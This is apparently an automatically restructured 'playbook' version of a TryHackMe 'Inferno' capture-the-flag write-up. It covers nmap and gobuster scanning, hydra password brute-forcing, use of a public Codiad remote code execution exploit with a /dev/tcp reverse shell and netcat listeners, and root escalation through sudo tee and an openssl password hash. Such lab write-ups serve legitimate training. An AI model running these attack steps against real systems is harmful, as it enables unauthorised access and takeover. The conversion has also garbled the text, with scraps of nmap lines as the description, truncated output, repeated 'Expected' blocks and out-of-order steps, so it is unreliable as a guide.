# Inferno

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-B43998AC61B758DD`
> Repository: xnomas/TryHackMe-Writeups
> Original path: Inferno/README.md
> Source: https://github.com/xnomas/TryHackMe-Writeups/blob/32b0e52657a746cd5ceeb229f0b1c4faa27e68b1/Inferno/README.md
> License: GPL
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Nmap: nmap -sC -sV -vv -oN nmap.txt $IP And oof.... this will be a massive one.:

## Concept

Nmap: nmap -sC -sV -vv -oN nmap.txt $IP And oof.... this will be a massive one.:

## Objective

Reproduce the documented solution for Inferno and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- WEB
- Gaining `/inferno` creds
- Gaining `/inferno` creds (command 2)

## Tools

nmap, gobuster, burpsuite, netcat, python, file, hydra, openssl, git

## Phases

### enumeration: Enumeration

Nmap: nmap -sC -sV -vv -oN nmap.txt $IP And oof.... this will be a massive one.:

**Expected:** 21/tcp    open  ftp?              syn-ack ttl 63
22/tcp    open  ssh               syn-ack ttl 63 OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 d7:ec:1a:7f:62:74:da:29:64:b3:ce:1e:e2:68:04:f7 (RSA)
| ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQDBR1uDh8+UHIoUl3J5AJApSgrmxFtvWtauxjTLxH9B5s9E0SThz3fljXo7uSL+2hjphfHyqrdAxoCGQJgRn/o5xGDSpoSoORBIxv1LVaZJlt/eIEhjDP48NP9l/wTRki9zZl5sNVyyyy/lobAj6BYH+dU3g++2su9Wcl0wmFChG5B2Kjrd9VSr6TC0XJpGfQxu+xJy29XtoTzKEiZCoLz3mZT7UqwsSgk38aZjEMKP9QDc0oa5v4JmKy4ikaR90CAcey9uIq8YQtSj+US7hteruG/HLo1AmOn9U3JAsVTd4vI1kp+Uu2vWLaWWjhfPqvbKEV/fravKSPd0EQJmg1eJ
|   256 de:4f:ee:fa:86:2e:fb:bd:4c:dc:f9:67:73:02:84:34 (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBKFhVdH50NAu45yKvSeeMqyvWl1aCZ1wyrHw2MzGY5DVosjZf/rUzrdDRS0u9QoIO4MpQAvEi7w7YG7zajosRN8=
|   256 e2:6d:8d:e1:a8:d0:bd:97:cb:9a:bc:03:c3:f8:d8:85 (ED25519)
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIAdzynTIlsSkYKaqfCAdSx5J2nfdoWFw1FcpKFIF8LRv
23/

### analysis: WEB

The source is bland and gives nothing, time for some gobuster.

```bash
gobuster dir -u http://$IP/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -t 30 -x js,txt,db,php,py
===============================================================
Gobuster v3.0.1
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@_FireFart_)
===============================================================
[+] Url:            http://{target_ip}/
[+] Threads:        30
[+] Wordlist:       /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
[+] Status codes:   200,204,301,302,307,401,403
[+] User Agent:     gobuster/3.0.1
[+] Extensions:     php,py,js,txt,db
[+] Timeout:        10s
===============================================================
2021/02/25 03:00:48 Starting gobuster
===============================================================
/inferno (Status: 401)
```

### analysis: Gaining `/inferno` creds

I made a users.txt list (just guessed them): Another login page, lets try for creds reusage. And shebam! We are at an admin dashboard. This is Codiad. Lets see what we can do.

Documented artifact:
admin
dante
inferno
user
alligieri

### analysis: Gaining `/inferno` creds (command 2)

I made a users.txt list (just guessed them): Another login page, lets try for creds reusage. And shebam! We are at an admin dashboard. This is Codiad. Lets see what we can do.

```bash
hydra -L users.txt -P /usr/share/wordlists/rockyou.txt $IP http-get /inferno/ -t 60 -I

Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2021-02-25 03:26:00
[DATA] max 20 tasks per 1 server, overall 20 tasks, 71721995 login tries (l:5/p:14344399), ~3586100 tries per task
[DATA] attacking http-get://{target_ip}:80/inferno/
[80][http-get] host: {target_ip}   login: admin   password: <REDACTED_SECRET>
```

### exploitation: DASHBOARD EXPLOITATION

We know that it is Codiad from the .git repo in the IDE. So lets google around for an exploit, and we have one:

```bash
git clone https://github.com/WangYihang/Codiad-Remote-Code-Execute-Exploit.git
```

**Expected:** $ python2 exploit.py http://admin:******@$IP/inferno/ 'admin' '******' {target_ip} 8888 linux
[+] Please execute the following command on your vps: 
echo 'bash -c "bash -i >/dev/tcp/{target_ip}/8889 0>&1 2>&1"' | nc -lnvp 8888
nc -lnvp 8889
[+] Please confirm that you have done the two command above [y/n]
[Y/n] Y

### exploitation: STABLE SHELL

Right, so here is the thing. If you stay in your bash shell, it gets killed. Because there is a process on the system that kills /bin/bash. How do we get around that? Well, we use the less comfortable /bin/sh:

```bash
python3 -c "import pty;pty.spawn('/bin/sh')"
export TERM=xterm;export SHELL=/bin/sh

//press Ctrl + Z

stty raw -echo;fg
```

### privilege_escalation: PRIVESC

Lets check if we have sudo rights:

```bash
sudo -l
Matching Defaults entries for dante on Inferno:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User dante may run the following commands on Inferno:
    (root) NOPASSWD: /usr/bin/tee
```

**Expected:** $ su usr
Password: 
# id
uid=0(root) gid=0(root) groups=0(root)
#

### privilege_escalation: PRIVESC (command 2)

Lets check if we have sudo rights:

```bash
LFILE=file_to_write
echo DATA | sudo tee -a "$LFILE"
```

**Expected:** $ su usr
Password: 
# id
uid=0(root) gid=0(root) groups=0(root)
#

### privilege_escalation: PRIVESC (command 3)

Lets check if we have sudo rights:

```bash
openssl passwd -1 -salt pass pass
$1$pass$7n8dxi2NaFhr8AFSXoNso/
```

**Expected:** $ su usr
Password: 
# id
uid=0(root) gid=0(root) groups=0(root)
#

## Source

- Repository: `xnomas/TryHackMe-Writeups`
- Path: `Inferno/README.md`
- Commit: `32b0e52657a746cd5ceeb229f0b1c4faa27e68b1`
- URL: https://github.com/xnomas/TryHackMe-Writeups/blob/32b0e52657a746cd5ceeb229f0b1c4faa27e68b1/Inferno/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
